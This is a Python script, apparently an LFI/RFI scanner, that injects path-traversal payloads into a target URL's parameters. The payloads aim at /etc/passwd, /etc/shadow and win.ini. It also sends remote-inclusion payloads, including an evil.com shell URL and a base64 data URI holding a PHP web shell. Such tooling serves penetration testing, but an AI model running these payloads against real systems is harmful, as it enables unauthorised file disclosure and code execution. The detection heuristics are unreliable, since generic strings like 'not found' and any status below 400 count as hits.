import requests
import sys
import json
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse

TIMEOUT = 10

LFI_PAYLOADS = [
    '../../../etc/passwd',
    '....//....//....//etc/passwd',
    '..%252f..%252f..%252fetc/passwd',
    '../../../etc/passwd%00',
    '....//....//....//etc/passwd%00',
    '..\\..\\..\\windows\\win.ini',
    '..%2f..%2f..%2fetc/passwd',
    '%2e%2e%2f%2e%2e%2f%2e%2e%2fetc/passwd',
    '/etc/passwd',
    '../../../etc/shadow',
    '../../../etc/issue',
    '../../../etc/hosts',
    '../../../etc/passwd%00.html',
    '../../../etc/passwd%2500',
    '....//....//....//....//etc/passwd',
    '..\\..\\..\\..\\etc\\passwd',
    '..%c0%ae..%c0%ae..%c0%aeetc/passwd',
    '..%252f..%252f..%252f..%252fetc/passwd',
]

RFI_PAYLOADS = [
    'http://evil.com/shell.txt',
    'https://google.com/robots.txt',
    'http://127.0.0.1:8080/test',
    'data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUW2NtZF0pOyA/Pg==',
]

ERROR_INDICATORS = [
    'failed to open stream',
    'include(',
    'require(',
    'Warning: include',
    'Warning: require',
    'No such file',
    'not found',
    'path traversal',
    'cannot open',
    'Permission denied',
    'root:x:0:0',
    'daemon:x:1:1',
    'bin:x:2:2',
    '[extensions]',
    'Microsoft Windows',
    'for 16-bit app support',
]


def get_params_from_url(url):
    parsed = urlparse(url)
    params = parse_qs(parsed.query)
    if not params:
        parsed = parsed._replace(query='file=test')
        return {'file': ['test']}, parsed
    return params, parsed


def inject_payload(url, param, payload):
    parsed = urlparse(url)
    params = parse_qs(parsed.query)
    params[param] = [payload]
    new_query = urlencode(params, doseq=True)
    new_url = urlunparse(parsed._replace(query=new_query))
    return new_url


def test_lfi(url, param, payload):
    test_url = inject_payload(url, param, payload)
    try:
        r = requests.get(test_url, timeout=TIMEOUT, allow_redirects=False)
        detected = [ind for ind in ERROR_INDICATORS if ind.lower() in r.text.lower()]
        return detected, r.status_code, r.text[:500]
    except requests.exceptions.RequestException as e:
        return None, None, str(e)


def test_rfi(url, param, payload):
    test_url = inject_payload(url, param, payload)
    try:
        r = requests.get(test_url, timeout=TIMEOUT * 2, allow_redirects=False)
        return r.status_code, r.text[:500]
    except requests.exceptions.Timeout:
        return None, 'Timeout'
    except requests.exceptions.RequestException as e:
        return None, str(e)


def scan_url(url):
    print('=' * 60)
    print('LFI / RFI SCANNER')
    print('=' * 60)
    print(f'Target: {url}')
    print()

    params, _ = get_params_from_url(url)
    results = {
        'url': url,
        'lfi': [],
        'rfi': [],
        'errors': [],
    }

    for param in params:
        print(f'[*] Testing parameter: {param}')

        for payload in LFI_PAYLOADS:
            indicators, status, snippet = test_lfi(url, param, payload)
            if indicators:
                print(f'  [+] LFI DETECTED via \'{param}\' with: {payload[:60]}')
                print(f'      Indicators: {indicators}')
                results['lfi'].append({
                    'parameter': param,
                    'payload': payload,
                    'indicators': indicators,
                    'status': status,
                })
            elif indicators is None:
                print(f'  [!] Error testing LFI payload: {payload[:40]}')

        for payload in RFI_PAYLOADS:
            status, info = test_rfi(url, param, payload)
            if status and status < 400:
                print(f'  [+] RFI DETECTED via \'{param}\' with: {payload[:60]}')
                print(f'      Status: {status}')
                results['rfi'].append({
                    'parameter': param,
                    'payload': payload,
                    'status': status,
                })

    print()
    if results['lfi']:
        print(f'[+] Found {len(results["lfi"])} LFI vulnerabilities')
    else:
        print('[-] No LFI vulnerabilities confirmed')

    if results['rfi']:
        print(f'[+] Found {len(results["rfi"])} RFI vulnerabilities')
    else:
        print('[-] No RFI vulnerabilities confirmed')

    print()
    print('=' * 60)
    print(json.dumps(results, indent=2))
    print('=' * 60)

    return results


def main():
    if len(sys.argv) < 2:
        print('Usage: python lfi_rfi_scanner.py <url>')
        sys.exit(1)
    url = sys.argv[1]
    scan_url(url)


if __name__ == '__main__':
    main()
